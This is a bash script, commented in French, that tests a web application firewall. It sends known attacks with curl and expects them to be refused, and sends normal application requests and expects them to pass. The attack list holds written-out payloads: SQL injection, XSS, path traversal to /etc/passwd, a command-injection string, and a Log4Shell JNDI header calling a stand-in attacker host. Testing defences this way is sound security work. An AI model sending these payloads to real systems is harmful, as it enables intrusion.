#!/usr/bin/env bash
# Tests du WAF (SCRUM-58) : attaques connues => refusées, requêtes normales de l'application => transmises.
# "refusée" = 403 (ModSecurity) ou 400 / 405 (requête invalide rejetée par Nginx avant même d'arriver à l'application).
# Une attaque ne compte comme refusée que si la page d'erreur est celle du WAF (Nginx) : le vrai site répond aussi 401 ou
# 403 à un visiteur non connecté, ce qui ne prouve rien sur le WAF.
# Usage : bash deploy/k8s/edge/waf/test-waf.sh [URL] [attaques]     (défaut : http://127.0.0.1:8090)
#   attaques : les 10 attaques seulement. À utiliser sur le vrai site, qui refuse à raison certaines requêtes « normales »
#   du script (sans connexion, ou origine localhost:5173).
# Code de sortie 0 si tous les tests passent. Ne contient aucune donnée réelle.
set -u
URL="${1:-http://127.0.0.1:8090}"
MODE="${2:-tout}"
case "$MODE" in tout|attaques) ;; *) echo "Mode inconnu : $MODE (attendu : attaques, ou rien)" >&2; exit 2 ;; esac
ok=0; ko=0

# resultat <nom> <bloque|passe> <corps de la réponse, puis code HTTP sur la dernière ligne>
resultat() {
  local nom="$1" attendu="$2" reponse="$3"
  local code="${reponse##*$'\n'}" refus_waf=non
  [[ "$code" =~ ^(403|400|405)$ && "$reponse" == *"<center>nginx"* ]] && refus_waf=oui
  if { [ "$attendu" = bloque ] && [ "$refus_waf" = oui ]; } ||
     { [ "$attendu" = passe ] && [[ "$code" =~ ^[23] ]]; }; then
    printf '  OK   %-55s %s\n' "$nom" "$code"; ok=$((ok+1))
  elif [ "$attendu" = bloque ] && [[ "$code" =~ ^4 ]]; then
    printf '  ECHEC %-54s %s (refusé par le site, pas par le WAF)\n' "$nom" "$code"; ko=$((ko+1))
  else
    printf '  ECHEC %-54s %s (attendu : %s)\n' "$nom" "$code" "$attendu"; ko=$((ko+1))
  fi
}

# verifier <nom> <bloque|passe> <arguments curl...>
verifier() {
  local nom="$1" attendu="$2"; shift 2
  resultat "$nom" "$attendu" "$(curl -s -w '\n%{http_code}' --max-time 10 "$@" | tr -d '\0')"
}

# json <nom> <bloque|passe> <méthode> <chemin> <corps> : le corps passe par l'entrée standard, en UTF-8 intact
# (sous Windows, curl réencode les arguments de la ligne de commande et casserait les accents)
json() {
  local nom="$1" attendu="$2" methode="$3" chemin="$4" corps="$5"
  resultat "$nom" "$attendu" "$(printf '%s' "$corps" | curl -s -w '\n%{http_code}' --max-time 10 \
    -X "$methode" -H 'Content-Type: application/json' --data-binary @- "$URL$chemin" | tr -d '\0')"
}

echo "== Attaques : doivent être bloquées (403)"
verifier "Injection SQL dans un paramètre"          bloque "$URL/api/offers?status=1'%20OR%20'1'='1"
verifier "Injection SQL UNION"                       bloque "$URL/api/offers?id=1%20UNION%20SELECT%20password%20FROM%20users"
verifier "XSS dans un paramètre"                     bloque "$URL/api/offers?q=%3Cscript%3Ealert(1)%3C/script%3E"
json "XSS dans un corps JSON (avis)" bloque POST "/api/reviews" '{"merchantId":1,"rating":5,"comment":"<script>document.location=\"http://x\"</script>"}'
json "Injection SQL dans l'email de connexion" bloque POST "/api/auth/login" "{\"email\":\"admin@example.com' OR 1=1--\",\"password\":\"x\"}"
verifier "Traversée de répertoires"                  bloque --path-as-is "$URL/api/products/../../../../etc/passwd"
# « ; » encodé (%3B) : avec un « ; » brut, rien n'est détecté à travers tailscale serve (constaté sur k3s-3)
verifier "Injection de commande"                     bloque "$URL/api/offers?q=%3Bcat%20/etc/passwd"
verifier "Log4Shell dans un en-tête"                 bloque -H 'User-Agent: ${jndi:ldap://attaquant.example/a}' "$URL/api/offers"
verifier "Scanner connu (sqlmap)"                    bloque -A 'sqlmap/1.8' "$URL/api/offers"
verifier "Méthode non autorisée (TRACE)"             bloque -X TRACE "$URL/api/offers"

if [ "$MODE" = tout ]; then
echo "== Exceptions : le reste doit rester bloqué"
verifier "session_id sur une autre page"             bloque "$URL/login?session_id=cs_test_exemple"
verifier "Injection SQL dans session_id"             bloque "$URL/payment-success?session_id=1'%20OR%20'1'='1"
echo "== Requêtes normales : doivent passer"
verifier "Page d'accueil"                            passe "$URL/"
verifier "Liste des offres"                          passe "$URL/api/offers/available"
verifier "Offre par identifiant"                     passe "$URL/api/offers/42"
json "Connexion JSON" passe POST "/api/auth/login" '{"email":"client@example.com","password":"Motdepasse1!"}'
json "Mot de passe avec caractères spéciaux" passe POST "/api/auth/register" "{\"email\":\"client@example.com\",\"password\":\"P@ss' OR \\\"1\\\"=\\\"1\\\" --;<b>\"}"
json "Changement de mot de passe" passe PUT "/api/auth/update-password" "{\"oldPassword\":\"Anc1en'--\",\"newPassword\":\"N0uveau<;>\"}"
json "Réservation (POST JSON)" passe POST "/api/reservations" '{"offerId":42,"quantity":2}'
json "Mise à jour d'offre (PUT)" passe PUT "/api/offers/42" '{"title":"Panier de légumes","price":4.5,"quantity":10}'
verifier "Suppression d'offre (DELETE)"              passe -X DELETE "$URL/api/offers/42"
json "Avis normal avec apostrophe" passe POST "/api/reviews" "{\"merchantId\":1,\"rating\":5,\"comment\":\"Très bon accueil, l'équipe est sympa !\"}"
verifier "Retour de paiement Stripe"                 passe -H 'Referer: https://checkout.stripe.com/' \
  "$URL/payment-success?session_id=cs_test_exemple"
verifier "Retour de paiement sans Referer"           passe "$URL/payment-success?session_id=cs_test_exemple"
verifier "Préflight CORS (OPTIONS)"                  passe -X OPTIONS -H 'Origin: http://localhost:5173' \
  -H 'Access-Control-Request-Method: PUT' "$URL/api/offers/42"
fi

echo
echo "Résultat : $ok OK, $ko échec(s)"
[ "$ko" -eq 0 ]
